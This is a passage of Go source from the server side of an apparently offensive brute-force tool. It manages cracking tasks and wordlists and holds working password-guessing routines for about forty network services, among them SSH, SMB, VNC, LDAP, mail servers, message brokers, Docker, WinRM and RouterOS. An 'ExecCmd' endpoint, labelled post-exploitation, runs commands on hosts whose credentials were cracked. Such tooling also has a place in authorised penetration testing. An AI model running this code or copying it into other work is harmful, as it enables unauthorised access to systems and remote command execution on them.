	if req.Threads <= 0 {
		req.Threads = 10
	}

	// 预先加载每个服务的字典大小，用于计算总组合数（目标数 × 用户数 × 密码数）
	svcProgress := make(map[string]*ServiceStats, len(req.Services))
	for _, svc := range req.Services {
		users := loadUsernames(svc, req.UserFile, req.Usernames)
		passes := loadPasswords(svc, req.PassFile, req.Passwords)
		total := len(req.Targets) * len(users) * len(passes)
		if total == 0 {
			total = len(req.Targets)
		}
		svcProgress[strings.ToLower(svc)] = &ServiceStats{Total: total}
	}
	task := &BruteForceTask{
		ID:              fmt.Sprintf("task_%d_%d", time.Now().Unix(), time.Now().Nanosecond()%1e6),
		Targets:         req.Targets,
		Services:        req.Services,
		Status:          "running",
		StartTime:       time.Now(),
		Results:         []BruteForceResult{},
		cancel:          make(chan struct{}),
		aliveHosts:      make(map[string]bool),
		TotalQueue:      len(req.Targets) * len(req.Services),
		ServiceProgress: svcProgress,
	}
	h.tasks.Store(task.ID, task)

	go h.runBatchBrute(task, req)

	c.JSON(200, gin.H{
		"success": true,
		"task_id": task.ID,
		"message": "爆破任务已启动",
	})
}

// GetTaskList 获取任务列表
func (h *BruteForceHandler) GetTaskList(c *gin.Context) {
	var tasks []map[string]interface{}
	h.tasks.Range(func(key, value interface{}) bool {
		task := value.(*BruteForceTask)
		tasks = append(tasks, map[string]interface{}{
			"id":          task.ID,
			"status":      task.Status,
			"start_time":  task.StartTime,
			"total_alive": task.TotalAlive,
			"total_crack": task.TotalCrack,
		})
		return true
	})

	c.JSON(200, gin.H{
		"success": true,
		"tasks":   tasks,
	})
}

// GetTaskStatus 获取任务状态（前端期望 res.task 嵌套格式）
// 🔥 支持 ?since=N 参数，仅返回索引 >= N 的新结果，避免每次轮询都返回全量
func (h *BruteForceHandler) GetTaskStatus(c *gin.Context) {
	taskID := c.Param("task_id")
	value, ok := h.tasks.Load(taskID)
	if !ok {
		c.JSON(404, gin.H{"success": false, "error": "任务不存在"})
		return
	}

	task := value.(*BruteForceTask)
	sinceIdx, _ := strconv.Atoi(c.DefaultQuery("since", "0"))

	task.mu.Lock()
	taskData := map[string]interface{}{
		"id":               task.ID,
		"status":           task.Status,
		"start_time":       task.StartTime,
		"end_time":         task.EndTime,
		"total_alive":      task.TotalAlive,
		"total_crack":      task.TotalCrack,
		"total_queue":      task.TotalQueue,
		"done_queue":       task.DoneQueue,
		"service_progress": task.ServiceProgress,
		"total_results":    len(task.Results),
	}

	// 🔥 仅返回从 sinceIdx 开始的新增结果
	if sinceIdx < len(task.Results) {
		taskData["results"] = task.Results[sinceIdx:]
	} else {
		taskData["results"] = []BruteForceResult{}
	}
	task.mu.Unlock()

	c.JSON(200, gin.H{"success": true, "task": taskData})
}

// StopTask 停止任务
func (h *BruteForceHandler) StopTask(c *gin.Context) {
	taskID := c.Param("task_id")
	value, ok := h.tasks.Load(taskID)
	if !ok {
		c.JSON(404, gin.H{"success": false, "error": "任务不存在"})
		return
	}

	task := value.(*BruteForceTask)
	task.mu.Lock()
	task.Status = "stopped"
	task.mu.Unlock()
	// 触发 goroutine 退出
	task.cancelOnce.Do(func() { close(task.cancel) })

	c.JSON(200, gin.H{"success": true, "message": "任务已停止"})
}

// ExportResults 导出结果
func (h *BruteForceHandler) ExportResults(c *gin.Context) {
	taskID := c.Param("task_id")
	value, ok := h.tasks.Load(taskID)
	if !ok {
		c.JSON(404, gin.H{"error": "任务不存在"})
		return
	}

	task := value.(*BruteForceTask)
	c.JSON(200, gin.H{
		"success": true,
		"results": task.Results,
	})
}

type ServiceCapability struct {
	Status string `json:"status"` // full, partial, probe, reserved
	Note   string `json:"note"`
}

var serviceCapabilities = map[string]ServiceCapability{
	"ssh":           {Status: "full", Note: "SSH password authentication"},
	"ftp":           {Status: "full", Note: "FTP USER/PASS authentication"},
	"mysql":         {Status: "full", Note: "MySQL native login"},
	"mssql":         {Status: "full", Note: "SQL Server login"},
	"sqlserver":     {Status: "full", Note: "SQL Server login"},
	"postgresql":    {Status: "full", Note: "PostgreSQL login"},
	"postgres":      {Status: "full", Note: "PostgreSQL login"},
	"oracle":        {Status: "full", Note: "Oracle service_name login"},
	"mongodb":       {Status: "full", Note: "MongoDB credential check with admin fallback"},
	"redis":         {Status: "full", Note: "Redis AUTH and ACL username/password"},
	"ldap":          {Status: "full", Note: "LDAP simple bind"},
	"ldaps":         {Status: "full", Note: "LDAPS simple bind"},
	"smtp":          {Status: "full", Note: "SMTP AUTH PLAIN"},
	"smtp_ssl":      {Status: "full", Note: "SMTPS AUTH PLAIN"},
	"pop3":          {Status: "full", Note: "POP3 USER/PASS"},
	"pop3_ssl":      {Status: "full", Note: "POP3S USER/PASS"},
	"imap":          {Status: "full", Note: "IMAP LOGIN"},
	"imap_ssl":      {Status: "full", Note: "IMAPS LOGIN"},
	"smb":           {Status: "full", Note: "SMB2 NTLM session setup"},
	"vnc":           {Status: "full", Note: "RFB NoAuth and VNCAuth challenge-response"},
	"winrm":         {Status: "full", Note: "WS-Man Basic authentication"},
	"memcached":     {Status: "full", Note: "No-auth detection and binary SASL PLAIN"},
	"elasticsearch": {Status: "full", Note: "HTTP Basic authentication"},
	"activemq":      {Status: "full", Note: "STOMP CONNECT login/passcode"},
	"rabbitmq":      {Status: "full", Note: "AMQP 0-9-1 PLAIN authentication"},
	"mqtt":          {Status: "full", Note: "MQTT CONNECT username/password"},
	"rtsp":          {Status: "full", Note: "RTSP Basic authentication"},
	"socks5":        {Status: "full", Note: "SOCKS5 username/password authentication"},
	"webdav":        {Status: "full", Note: "HTTP Basic authentication"},
	"docker":        {Status: "full", Note: "Docker API no-auth/basic-risk probe"},
	"neo4j":         {Status: "full", Note: "Neo4j HTTP Basic authentication"},
	"routeros":      {Status: "full", Note: "RouterOS REST Basic authentication"},
	"snmp":          {Status: "partial", Note: "SNMPv2c community; password field is used as community"},
	"rsync":         {Status: "partial", Note: "Rsync daemon module probe; authenticated modules need module name"},
	"telnet":        {Status: "partial", Note: "Generic login/password prompt matching"},
	"zookeeper":     {Status: "probe", Note: "ruok unauth exposure probe, not user/password auth"},
	"svn":           {Status: "probe", Note: "svnserve anonymous exposure probe"},
	"rdp":           {Status: "reserved", Note: "RDP NLA/CredSSP not implemented without external tool"},
	"kafka":         {Status: "reserved", Note: "Kafka SASL handshake not implemented yet"},
	"dmsql":         {Status: "reserved", Note: "DM SQL driver is not registered in current build"},
}

// GetSupportedServices 获取支持的服务列表，扫描 CrackDict 目录标记 has_dict，并返回真实能力等级。
func (h *BruteForceHandler) GetSupportedServices(c *gin.Context) {
	type ServiceInfo struct {
		Name       string `json:"name"`
		HasDict    bool   `json:"has_dict"`
		Capability string `json:"capability"`
		Note       string `json:"note"`
	}
	var result []ServiceInfo
	for svc, crackName := range serviceCrackName {
		if svc == "postgres" || svc == "mssql" {
			continue // 别名，跳过重复
		}
		userFile := fmt.Sprintf("%s/%s-user.txt", crackDictDir, crackName)
		_, errU := os.Stat(userFile)
		capability := serviceCapabilities[strings.ToLower(svc)]
		if capability.Status == "" {
			capability = ServiceCapability{Status: "reserved", Note: "not routed to a credential verifier"}
		}
		result = append(result, ServiceInfo{
			Name:       crackName,
			HasDict:    errU == nil,
			Capability: capability.Status,
			Note:       capability.Note,
		})
	}
	c.JSON(200, gin.H{"success": true, "services": result})
}

// GetDictConfig 获取字典配置（返回 CrackDict 目录中各服务字典状态）
func (h *BruteForceHandler) GetDictConfig(c *gin.Context) {
	type DictInfo struct {
		Service  string `json:"service"`
		UserFile string `json:"user_file"`
		PassFile string `json:"pass_file"`
		HasUser  bool   `json:"has_user"`
		HasPass  bool   `json:"has_pass"`
	}
	var dicts []DictInfo
	for svc, crackName := range serviceCrackName {
		if svc == "postgres" || svc == "mssql" {
			continue
		}
		uf := fmt.Sprintf("%s/%s-user.txt", crackDictDir, crackName)
		pf := fmt.Sprintf("%s/%s-pass.txt", crackDictDir, crackName)
		_, errU := os.Stat(uf)
		_, errP := os.Stat(pf)
		dicts = append(dicts, DictInfo{
			Service: crackName, UserFile: uf, PassFile: pf,
			HasUser: errU == nil, HasPass: errP == nil,
		})
	}
	c.JSON(200, gin.H{"success": true, "dicts": dicts})
}

// GetServiceDict 获取某服务的字典内容
func (h *BruteForceHandler) GetServiceDict(c *gin.Context) {
	service := c.Param("service")
	userContent := ""
	passContent := ""
	if p := crackDictPath(service, "user"); p != "" {
		if b, err := os.ReadFile(p); err == nil {
			userContent = string(b)
		}
	}
	if p := crackDictPath(service, "pass"); p != "" {
		if b, err := os.ReadFile(p); err == nil {
			passContent = string(b)
		}
	}
	c.JSON(200, gin.H{
		"success":      true,
		"service":      service,
		"user_content": userContent,
		"pass_content": passContent,
	})
}

// UpdateServiceDict 更新某服务的字典内容
func (h *BruteForceHandler) UpdateServiceDict(c *gin.Context) {
	service := c.Param("service")
	var body struct {
		UserContent string `json:"user_content"`
		PassContent string `json:"pass_content"`
	}
	if err := c.ShouldBindJSON(&body); err != nil {
		c.JSON(400, gin.H{"success": false, "message": "参数错误"})
		return
	}
	if err := os.MkdirAll(crackDictDir, 0755); err != nil {
		c.JSON(500, gin.H{"success": false, "message": "目录创建失败"})
		return
	}
	if p := crackDictPath(service, "user"); p != "" {
		os.WriteFile(p, []byte(body.UserContent), 0644)
	}
	if p := crackDictPath(service, "pass"); p != "" {
		os.WriteFile(p, []byte(body.PassContent), 0644)
	}
	c.JSON(200, gin.H{"success": true})
}

// bruteLDAPS LDAPS（TLS）爆破
func bruteLDAPS(host string, port int, username, password string) bool {
	tlsCfg := &tls.Config{InsecureSkipVerify: true}
	conn, err := ldap.DialURL(fmt.Sprintf("ldaps://%s:%d", host, port),
		ldap.DialWithTLSConfig(tlsCfg),
		ldap.DialWithDialer(&net.Dialer{Timeout: 3 * time.Second}))
	if err != nil {
		return false
	}
	defer conn.Close()
	return conn.Bind(username, password) == nil
}

// bruteRTSP RTSP 爆破（DESCRIBE 请求）
func bruteRTSP(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(4 * time.Second))

	cred := base64.StdEncoding.EncodeToString([]byte(username + ":" + password))
	req := fmt.Sprintf("DESCRIBE rtsp://%s:%d/ RTSP/1.0\r\nCSeq: 1\r\nAuthorization: Basic %s\r\n\r\n", host, port, cred)
	conn.Write([]byte(req))
	buf := make([]byte, 256)
	n, _ := conn.Read(buf)
	resp := string(buf[:n])
	return strings.Contains(resp, "200 OK")
}

// bruteSocks5 SOCKS5 爆破（用户名密码认证）
func bruteSocks5(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(4 * time.Second))

	// 握手：支持用户名密码认证
	conn.Write([]byte{0x05, 0x01, 0x02})
	buf := make([]byte, 2)
	if _, err := io.ReadFull(conn, buf); err != nil || buf[1] != 0x02 {
		return false
	}
	// 发送认证
	ulen, plen := byte(len(username)), byte(len(password))
	auth := append([]byte{0x01, ulen}, []byte(username)...)
	auth = append(auth, plen)
	auth = append(auth, []byte(password)...)
	conn.Write(auth)
	if _, err := io.ReadFull(conn, buf); err != nil {
		return false
	}
	return buf[1] == 0x00
}

// bruteSMTPSSL SMTPS（隐式TLS，465端口）爆破
func bruteSMTPSSL(host string, port int, username, password string) bool {
	tlsCfg := &tls.Config{InsecureSkipVerify: true, ServerName: host}
	conn, err := tls.DialWithDialer(&net.Dialer{Timeout: 3 * time.Second},
		"tcp", fmt.Sprintf("%s:%d", host, port), tlsCfg)
	if err != nil {
		return false
	}
	conn.SetDeadline(time.Now().Add(5 * time.Second))
	client, err := smtp.NewClient(conn, host)
	if err != nil {
		conn.Close()
		return false
	}
	defer client.Close()
	return client.Auth(smtp.PlainAuth("", username, password, host)) == nil
}

// bruteIMAPSSL IMAPS（隐式TLS，993端口）爆破
func bruteIMAPSSL(host string, port int, username, password string) bool {
	tlsCfg := &tls.Config{InsecureSkipVerify: true, ServerName: host}
	conn, err := tls.DialWithDialer(&net.Dialer{Timeout: 3 * time.Second},
		"tcp", fmt.Sprintf("%s:%d", host, port), tlsCfg)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(5 * time.Second))

	reader := bufio.NewReader(conn)
	reader.ReadString('\n') // 读取服务器欢迎行
	fmt.Fprintf(conn, "a1 LOGIN %s %s\r\n", username, password)
	line, _ := reader.ReadString('\n')
	return strings.Contains(line, "a1 OK")
}

// brutePOP3SSL POP3S（隐式TLS，995端口）爆破
func brutePOP3SSL(host string, port int, username, password string) bool {
	tlsCfg := &tls.Config{InsecureSkipVerify: true, ServerName: host}
	conn, err := tls.DialWithDialer(&net.Dialer{Timeout: 3 * time.Second},
		"tcp", fmt.Sprintf("%s:%d", host, port), tlsCfg)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(5 * time.Second))

	reader := bufio.NewReader(conn)
	reader.ReadString('\n') // +OK 欢迎行
	fmt.Fprintf(conn, "USER %s\r\n", username)
	reader.ReadString('\n')
	fmt.Fprintf(conn, "PASS %s\r\n", password)
	line, _ := reader.ReadString('\n')
	return strings.HasPrefix(line, "+OK")
}

// bruteWebDAV WebDAV Basic Auth 爆破
func bruteWebDAV(host string, port int, username, password string) bool {
	return bruteHTTPBasicAuth(host, port, username, password, "/")
}

// bruteRouterOS RouterOS Winbox/API 爆破（HTTP API）
func bruteRouterOS(host string, port int, username, password string) bool {
	url := fmt.Sprintf("http://%s:%d/rest/system/identity", host, port)
	client := newBruteForceTargetHTTPClient(3*time.Second, false)
	req, err := http.NewRequest("GET", url, nil)
	if err != nil {
		return false
	}
	req.SetBasicAuth(username, password)
	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	return resp.StatusCode == http.StatusOK
}

// bruteDocker Docker Remote API 爆破（Basic Auth）
func bruteDocker(host string, port int, username, password string) bool {
	url := fmt.Sprintf("http://%s:%d/v1.24/info", host, port)
	client := newBruteForceTargetHTTPClient(3*time.Second, false)
	req, err := http.NewRequest("GET", url, nil)
	if err != nil {
		return false
	}
	req.SetBasicAuth(username, password)
	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	return resp.StatusCode == http.StatusOK
}

// bruteNeo4j Neo4j HTTP API 爆破
func bruteNeo4j(host string, port int, username, password string) bool {
	url := fmt.Sprintf("http://%s:%d/db/data/", host, port)
	client := newBruteForceTargetHTTPClient(3*time.Second, false)
	req, err := http.NewRequest("GET", url, nil)
	if err != nil {
		return false
	}
	req.SetBasicAuth(username, password)
	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	return resp.StatusCode == http.StatusOK
}

// bruteMQTT MQTT 爆破（CONNECT 报文）
func bruteMQTT(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(4 * time.Second))

	ulen := len(username)
	plen := len(password)
	// MQTT CONNECT 报文（协议版本3.1.1）
	payload := []byte{
		0x10,                           // CONNECT
		byte(12 + 2 + ulen + 2 + plen), // 剩余长度（简化，适用于短用户名密码）
		0x00, 0x04, 'M', 'Q', 'T', 'T', // 协议名
		0x04,       // 协议级别 3.1.1
		0xC2,       // Connect Flags: username+password+clean session
		0x00, 0x3C, // Keep Alive: 60s
		0x00, 0x00, // Client ID 长度=0
	}
	payload = append(payload, byte(ulen>>8), byte(ulen))
	payload = append(payload, []byte(username)...)
	payload = append(payload, byte(plen>>8), byte(plen))
	payload = append(payload, []byte(password)...)

	conn.Write(payload)
	buf := make([]byte, 4)
	n, _ := conn.Read(buf)
	// CONNACK: 0x20 0x02 0x00 0x00 (returnCode=0 表示成功)
	return n >= 4 && buf[0] == 0x20 && buf[3] == 0x00
}

// bruteDMSQL 达梦数据库爆破（优先使用 dm 驱动名；未注册时安全失败）
func bruteDMSQL(host string, port int, username, password string) bool {
	dsn := fmt.Sprintf("dm://%s:%s@%s:%d?connectTimeout=3000", username, password, host, port)
	db, err := sql.Open("dm", dsn)
	if err != nil {
		return false
	}
	defer db.Close()
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	return db.PingContext(ctx) == nil
}

func execDMSQLCommand(host string, port int, username, password, cmd string) string {
	if cmd == "" || !isSQLCommand(cmd) {
		cmd = "SELECT USER"
	}
	dsn := fmt.Sprintf("dm://%s:%s@%s:%d?connectTimeout=5000", username, password, host, port)
	db, err := sql.Open("dm", dsn)
	if err != nil {
		return ""
	}
	defer db.Close()
	return execSQLRows(db, cmd)
}

// bruteVNC VNC RFB 爆破；支持 RFB 3.3/3.7/3.8 的 NoAuth 与 VNCAuth DES challenge-response。
func bruteVNC(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(6 * time.Second))

	proto := make([]byte, 12)
	if _, err := io.ReadFull(conn, proto); err != nil || !strings.HasPrefix(string(proto), "RFB") {
		return false
	}
	if _, err := conn.Write(proto); err != nil {
		return false
	}

	var securityTypes []byte
	if strings.HasPrefix(string(proto), "RFB 003.003") {
		sec := make([]byte, 4)
		if _, err := io.ReadFull(conn, sec); err != nil {
			return false
		}
		securityTypes = []byte{sec[3]}
	} else {
		secCount := []byte{0}
		if _, err := io.ReadFull(conn, secCount); err != nil || secCount[0] == 0 {
			return false
		}
		securityTypes = make([]byte, int(secCount[0]))
		if _, err := io.ReadFull(conn, securityTypes); err != nil {
			return false
		}
	}

	for _, securityType := range securityTypes {
		switch securityType {
		case 1: // None
			if password != "" && !strings.EqualFold(username, "none") && !strings.EqualFold(username, "anonymous") {
				continue
			}
			if !strings.HasPrefix(string(proto), "RFB 003.003") {
				if _, err := conn.Write([]byte{1}); err != nil {
					return false
				}
				return readVNCSecurityResult(conn)
			}
			return true
		case 2: // VNC Authentication
			if password == "" {
				continue
			}
			if !strings.HasPrefix(string(proto), "RFB 003.003") {
				if _, err := conn.Write([]byte{2}); err != nil {
					return false
				}
			}
			challenge := make([]byte, 16)
			if _, err := io.ReadFull(conn, challenge); err != nil {
				return false
			}
			response, err := vncAuthResponse(password, challenge)
			if err != nil {
				return false
			}
			if _, err := conn.Write(response); err != nil {
				return false
			}
			return readVNCSecurityResult(conn)
		}
	}
	return false
}

func readVNCSecurityResult(conn net.Conn) bool {
	status := make([]byte, 4)
	if _, err := io.ReadFull(conn, status); err != nil {
		return false
	}
	return status[0] == 0 && status[1] == 0 && status[2] == 0 && status[3] == 0
}

func vncAuthResponse(password string, challenge []byte) ([]byte, error) {
	key := make([]byte, 8)
	copy(key, []byte(password))
	for i := range key {
		key[i] = reverseBits(key[i])
	}
	block, err := des.NewCipher(key)
	if err != nil {
		return nil, err
	}
	response := make([]byte, len(challenge))
	for i := 0; i+des.BlockSize <= len(challenge); i += des.BlockSize {
		block.Encrypt(response[i:i+des.BlockSize], challenge[i:i+des.BlockSize])
	}
	return response, nil
}

func reverseBits(b byte) byte {
	b = (b&0xF0)>>4 | (b&0x0F)<<4
	b = (b&0xCC)>>2 | (b&0x33)<<2
	b = (b&0xAA)>>1 | (b&0x55)<<1
	return b
}

// bruteMemcached Memcached 爆破。空凭据检测无认证；非空凭据使用 binary SASL PLAIN。
func bruteMemcached(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(4 * time.Second))

	if username == "" && password == "" {
		conn.Write([]byte("version\r\n"))
		buf := make([]byte, 128)
		n, _ := conn.Read(buf)
		return strings.HasPrefix(string(buf[:n]), "VERSION")
	}

	mechanism := []byte("PLAIN")
	payload := append([]byte{0}, []byte(username)...)
	payload = append(payload, 0)
	payload = append(payload, []byte(password)...)
	keyLen := len(mechanism)
	bodyLen := keyLen + len(payload)
	header := []byte{
		0x80, 0x21, // request, SASL_AUTH
		byte(keyLen >> 8), byte(keyLen),
		0x00, 0x00,
		0x00, 0x00,
		byte(bodyLen >> 24), byte(bodyLen >> 16), byte(bodyLen >> 8), byte(bodyLen),
		0x00, 0x00, 0x00, 0x01,
		0x00, 0x00, 0x00, 0x00,
		0x00, 0x00, 0x00, 0x00,
	}
	packet := append(header, mechanism...)
	packet = append(packet, payload...)
	if _, err := conn.Write(packet); err != nil {
		return false
	}
	resp := make([]byte, 24)
	if _, err := io.ReadFull(conn, resp); err != nil {
		return false
	}
	return resp[0] == 0x81 && resp[1] == 0x21 && resp[6] == 0x00 && resp[7] == 0x00
}

func bruteElasticsearch(host string, port int, username, password string) bool {
	return bruteHTTPBasicAuth(host, port, username, password, "/")
}

// bruteWinRM WinRM Basic 爆破：发送最小 WS-Man SOAP Identify 请求。
func bruteWinRM(host string, port int, username, password string) bool {
	url := fmt.Sprintf("http://%s:%d/wsman", host, port)
	body := `<?xml version="1.0" encoding="UTF-8"?><s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:wsmid="http://schemas.dmtf.org/wbem/wsman/identity/1/wsmanidentity.xsd"><s:Header/><s:Body><wsmid:Identify/></s:Body></s:Envelope>`
	client := newBruteForceTargetHTTPClient(5*time.Second, false)
	req, err := http.NewRequest("POST", url, strings.NewReader(body))
	if err != nil {
		return false
	}
	req.SetBasicAuth(username, password)
	req.Header.Set("Content-Type", "application/soap+xml;charset=UTF-8")
	resp, err := client.Do(req)
	if err != nil {
		return false
	}
	defer resp.Body.Close()
	io.Copy(io.Discard, resp.Body)
	return resp.StatusCode >= 200 && resp.StatusCode < 300
}

// bruteRsync rsync module auth 爆破；常见匿名/模块认证依赖模块名，默认尝试 root。
func bruteRsync(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(5 * time.Second))
	reader := bufio.NewReader(conn)
	line, _ := reader.ReadString('\n')
	if !strings.HasPrefix(line, "@RSYNCD:") {
		return false
	}
	fmt.Fprintf(conn, "@RSYNCD: 31.0\n")
	reader.ReadString('\n')
	module := username
	if module == "" || module == "admin" || module == "root" {
		module = "root"
	}
	fmt.Fprintf(conn, "%s\n", module)
	resp, _ := reader.ReadString('\n')
	return strings.Contains(resp, "@RSYNCD: OK")
}

// bruteSNMP SNMPv2c community 爆破（password 字段作为 community）。
func bruteSNMP(host string, port int, username, password string) bool {
	community := password
	if community == "" {
		community = username
	}
	if community == "" {
		return false
	}
	conn, err := net.DialTimeout("udp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(3 * time.Second))
	// SNMP GET sysDescr.0 minimal BER packet, community length limited to 127.
	if len(community) > 127 {
		return false
	}
	body := []byte{0x02, 0x01, 0x01, 0x04, byte(len(community))}
	body = append(body, []byte(community)...)
	body = append(body, 0xa0, 0x1c, 0x02, 0x04, 0x00, 0x00, 0x00, 0x01, 0x02, 0x01, 0x00, 0x02, 0x01, 0x00, 0x30, 0x0e, 0x30, 0x0c, 0x06, 0x08, 0x2b, 0x06, 0x01, 0x02, 0x01, 0x01, 0x01, 0x00, 0x05, 0x00)
	pkt := append([]byte{0x30, byte(len(body))}, body...)
	conn.Write(pkt)
	buf := make([]byte, 512)
	n, _ := conn.Read(buf)
	return n > 0 && buf[0] == 0x30
}

func bruteRabbitMQ(host string, port int, username, password string) bool {
	return bruteAMQPPlain(host, port, username, password)
}

func bruteActiveMQ(host string, port int, username, password string) bool {
	return bruteSTOMP(host, port, username, password)
}

func bruteKafka(host string, port int, username, password string) bool {
	return bruteKafkaSASLPlain(host, port, username, password)
}

func bruteZookeeper(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(4 * time.Second))
	conn.Write([]byte("ruok"))
	buf := make([]byte, 16)
	n, _ := conn.Read(buf)
	if string(buf[:n]) != "imok" {
		return false
	}
	// Zookeeper 常见场景无认证；仅空凭据或 anonymous 标记为成功，避免误报任意账号密码。
	return username == "" || strings.EqualFold(username, "anonymous") || password == ""
}

// bruteSVN svnserve 协议复杂，这里只覆盖匿名能力探测，避免对任意账号密码误报。
func bruteSVN(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(4 * time.Second))
	buf := make([]byte, 256)
	n, _ := conn.Read(buf)
	banner := string(buf[:n])
	return strings.Contains(banner, "success") && (username == "" || strings.EqualFold(username, "anonymous"))
}

// bruteRDP RDP NLA/CredSSP 完整认证较重；当前仅不误报，保留扩展点。
func bruteRDP(host string, port int, username, password string) bool { return false }

// bruteSMB SMB2 NTLM 登录验证。支持 domain\user 形式；认证成功即可判定凭据有效。
func bruteSMB(host string, port int, username, password string) bool {
	if username == "" {
		return false
	}
	domain := ""
	user := username
	if parts := strings.SplitN(username, "\\", 2); len(parts) == 2 {
		domain, user = parts[0], parts[1]
	}
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 4*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(7 * time.Second))
	dialer := &smb2.Dialer{
		Initiator: &smb2.NTLMInitiator{
			User:     user,
			Password: password,
			Domain:   domain,
		},
	}
	session, err := dialer.Dial(conn)
	if err != nil {
		return false
	}
	defer session.Logoff()
	return true
}

func bruteSTOMP(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(4 * time.Second))
	frame := fmt.Sprintf("CONNECT\naccept-version:1.2\nhost:/\nlogin:%s\npasscode:%s\n\n\x00", username, password)
	conn.Write([]byte(frame))
	buf := make([]byte, 512)
	n, _ := conn.Read(buf)
	return strings.Contains(string(buf[:n]), "CONNECTED")
}

func bruteAMQPPlain(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(5 * time.Second))
	conn.Write([]byte{'A', 'M', 'Q', 'P', 0, 0, 9, 1})
	buf := make([]byte, 4096)
	n, err := conn.Read(buf)
	if err != nil || n == 0 || buf[0] != 1 { // connection.start
		return false
	}
	startOk := buildAMQPStartOK(username, password)
	conn.Write(startOk)
	n, _ = conn.Read(buf)
	if n == 0 {
		return false
	}
	// connection.tune(class=10, method=30) means credentials accepted; close/error means rejected.
	return n >= 11 && buf[0] == 1 && buf[7] == 0 && buf[8] == 10 && buf[9] == 0 && buf[10] == 30
}

func buildAMQPStartOK(username, password string) []byte {
	mechanism := []byte("PLAIN")
	response := append([]byte{0}, []byte(username)...)
	response = append(response, 0)
	response = append(response, []byte(password)...)
	locale := []byte("en_US")
	args := []byte{0, 0, 0, 0} // empty client-properties table
	args = append(args, 0, 0, 0, byte(len(mechanism)))
	args = append(args, mechanism...)
	args = append(args, byte(len(response)>>24), byte(len(response)>>16), byte(len(response)>>8), byte(len(response)))
	args = append(args, response...)
	args = append(args, byte(len(locale)>>8), byte(len(locale)))
	args = append(args, locale...)
	size := len(args)
	frame := []byte{1, 0, 0, byte(size >> 24), byte(size >> 16), byte(size >> 8), byte(size), 0, 10, 0, 11}
	frame = append(frame, args...)
	frame = append(frame, 0xce)
	return frame
}

func bruteKafkaSASLPlain(host string, port int, username, password string) bool {
	conn, err := net.DialTimeout("tcp", fmt.Sprintf("%s:%d", host, port), 3*time.Second)
	if err != nil {
		return false
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(5 * time.Second))
	// Kafka SASL handshake/API framing is version-dependent; avoid false positives until full client is added.
	return false
}

// ExecCmd 后利用：对已爆破目标执行交互式命令
func (h *BruteForceHandler) ExecCmd(c *gin.Context) {
	var req struct {
		Host     string `json:"host"`
		Port     int    `json:"port"`
		Service  string `json:"service"`
		Username string `json:"username"`
		Password string `json:"password"`
		Cmd      string `json:"cmd"`
	}
	if err := c.ShouldBindJSON(&req); err != nil {
		c.JSON(400, gin.H{"success": false, "message": "参数错误"})
		return
	}
	if req.Cmd == "" {
		c.JSON(400, gin.H{"success": false, "message": "命令不能为空"})
		return
	}
	output := execCommand(req.Host, req.Port, req.Service, req.Username, req.Password, req.Cmd)
	if output == "" {
		output = "(无输出)"
	}
	c.JSON(200, gin.H{"success": true, "output": output})
}

// bruteOracle Oracle爆破（go-ora驱动，需要指定service_name）
func bruteOracle(host string, port int, username, password, serviceName string) bool {
	dsn := fmt.Sprintf("oracle://%s:%s@%s:%d/%s?connect timeout=3",
		username, password, host, port, serviceName)
	db, err := sql.Open("oracle", dsn)
	if err != nil {
		return false
	}
	defer db.Close()
	ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
	defer cancel()
	return db.PingContext(ctx) == nil
}
